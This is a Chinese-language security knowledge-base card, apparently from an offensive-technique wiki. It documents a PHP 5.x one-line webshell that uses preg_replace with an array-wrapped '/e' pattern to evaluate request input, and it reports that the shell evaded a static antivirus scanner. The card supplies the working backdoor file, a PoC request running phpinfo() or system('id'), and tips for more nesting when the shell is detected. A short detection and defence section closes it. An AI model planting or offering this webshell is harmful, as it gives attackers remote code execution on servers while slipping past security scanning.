---
id: web-php-rce-webshell-preg-replace-array-e-modifier-evasion
title: PHP WebShell 免杀：把 /e 模式的 preg_replace 写成数组形式 preg_replace(array("/.*/e"), $_REQUEST["a"], "") 绕过静态查杀
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-preg-replace-array-e-evasion
tags:
- php
- webshell
- av-bypass
- static-scan
- preg-replace
- e-modifier
- callback
- array
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:52:17+08:00'
  notes: 已对照原文核对：preg_replace(array('/.*/e'), $_REQUEST['a'], '') 0 检出、浏览器 a=phpinfo() 在 PHP 5.4.45 执行成功、一维/多维数组下标调用 4 级与 2 级的对比基线一致；dedup 候选 pregreplace /e 大小写黑名单绕过卡为 related（应用内 /e 求值），场景/PoC 不同，--force 理由成立。
url: /docs/web/php/rce/web-php-rce-webshell-preg-replace-array-e-modifier-evasion/
draft: false
kb_aliases:
- preg_replace 数组 /e 免杀
- array("/.*/e") 一句话
- 数组包装 preg_replace 回调
- preg_replace /e 查杀绕过
- 数组形式回调函数绕过
---

## 一句话结论

在 PHP 5.x 下把一句话写成 `preg_replace(array("/.*/e"), $_REQUEST["a"], "");`：pattern 用数组包住带 `/e` 的正则 `/.*/e`，空 subject 也会被 `.*` 匹配，`/e` 修饰符把替换串（即 `$_REQUEST["a"]` 的用户输入）当 PHP 代码求值执行；原文实测静态查杀引擎对数组形态检测较弱，对该文件给出 0「正常」，浏览器 `?a=phpinfo()` 即执行代码。

## 原理

- **`/e` 修饰符**：PHP 5.x 的 `preg_replace` 支持 `e`（PREG_REPLACE_EVAL），会把 replacement 字符串当作 PHP 代码 eval 后再替换；pattern 命中 subject 才会求值。这里 pattern `/.*/e` 对空字符串 subject `""` 也匹配成功（`.*` 可匹配空串），因此一定进入求值。
- **replacement 来自请求**：替换串是 `$_REQUEST["a"]`，即攻击者提交的 PHP 代码（如 `phpinfo()`、`system('id');`），执行结果由 preg_replace 返回并被丢弃（不影响执行）。
- **数组 pattern 的作用**：`preg_replace` 允许 pattern 为数组（逐条对 subject 匹配替换）。文章作者的思路是：直接写 `$a[0]($b)` 式变量函数会被查杀报「变量函数」（原文测一维数组下标调用为 4 级、多维数组为 2 级），而对「数组」的检测本身较弱；于是保留「回调函数」路线、把 sink 换成数组形式的 `preg_replace(array("/.*/e"), ...)`，静态引擎的规则在数组/回调嵌套下失配，整文件 0 检出。
- **为什么成立**：运行时语义由 PHP 的 preg_replace + /e 决定，数组形式完全合法；静态查杀规则只覆盖少数「函数名 + 超全局」直接形态，对数组包裹的 pattern 与 /e 的 eval 语义没有建模。
- **版本边界**：`/e` 修饰符自 PHP 7.0 起移除（Deprecated 后报错），仅 PHP 5.x 可用。

## 触发条件

- 目标为 PHP 5.x（`/e` 仍可用，原文实测 PHP 5.4.45）；`preg_replace` 未被 `disable_functions` 禁用。
- 攻击者能把 PHP 文件写入 Web 目录并被访问；参数 `a` 可控（GET/POST/COOKIE 任一，`$_REQUEST` 取）。
- 静态查杀引擎依赖关键字/固定结构匹配，对数组形式的回调 sink 检测能力弱。

## 利用步骤

1. 落地文件：

   ```php
   <?php
   preg_replace(array("/.*/e"), $_REQUEST["a"], "");
   ?>
   ```

2. 访问 `http://target/1.php?a=phpinfo()` 验证执行；或 `a=system('id');`、`a=file_put_contents(...)` 等。
3. 被查杀命中时：pattern 套更多层数组、改用 `preg_replace_callback` 或其他回调函数，或叠加变量追踪欺骗等手法（见 0x03 其它手法）。
4. 注意目标 PHP 版本：PHP 7+ 需换用其他 sink。

## PoC

```php
<?php
preg_replace(array("/.*/e"), $_REQUEST["a"], "");
?>
```

```http
GET /1.php?a=phpinfo() HTTP/1.1
Host: target
```

```text
预期：pattern /.*/e 匹配空串，replacement=$_REQUEST["a"] 被当作 PHP 代码求值 → 页面出现 phpinfo 输出。
```

## 变体与关联

- 同族 `/e` 代码执行：[[web-php-rce-preg-replace-e-modifier-case-insensitive-blacklist-bypass]]（`preg_replace("/.../ei", $用户输入, $用户输入)` 通用 /e 求值 + 黑名单大小写绕过）；[[web-php-rce-phpmyadmin-cve-2016-5734-find-replace-preg-replace-e]]。
- 数组包裹调用/回调的思路：[[web-php-rce-webshell-array-element-wrapper-call-assert-evasion]]（数组元素包裹变量函数调用破坏结构匹配）；[[web-php-rce-webshell-array-filter-base64-callback-params]]（array_filter 回调）。
- 变体：多维数组 `$a=array(array("assert")); $a[0][0]($_GET[a]);` 在原文被测引擎上风险只降到 2 级（仍有「变量函数」判定），不如本卡彻底；`preg_replace_callback('/.*/', $_REQUEST['a'], '')` 一类回调写法同源。
- 边界：PHP 7 无 `/e`；`disable_functions` 可禁 preg_replace；RASP/动态检测可 hook preg_replace 的 /e 求值。

## 检测与防御

- 静态检测：检出 `preg_replace` 的 pattern 中含 `/e` 或 `e` 修饰符（含数组 pattern、动态拼接的 pattern）；检出 `preg_replace(..., $_GET/$_POST/$_REQUEST/...)` 的 replacement 来自请求；把数组形式回调纳入规则。
- 防御：升级 PHP 7+（/e 移除）；`disable_functions` 加入 preg_replace；上传目录禁止执行、Web 目录只读；RASP 监控 `preg_replace` 的 /e 标志与 eval 行为。
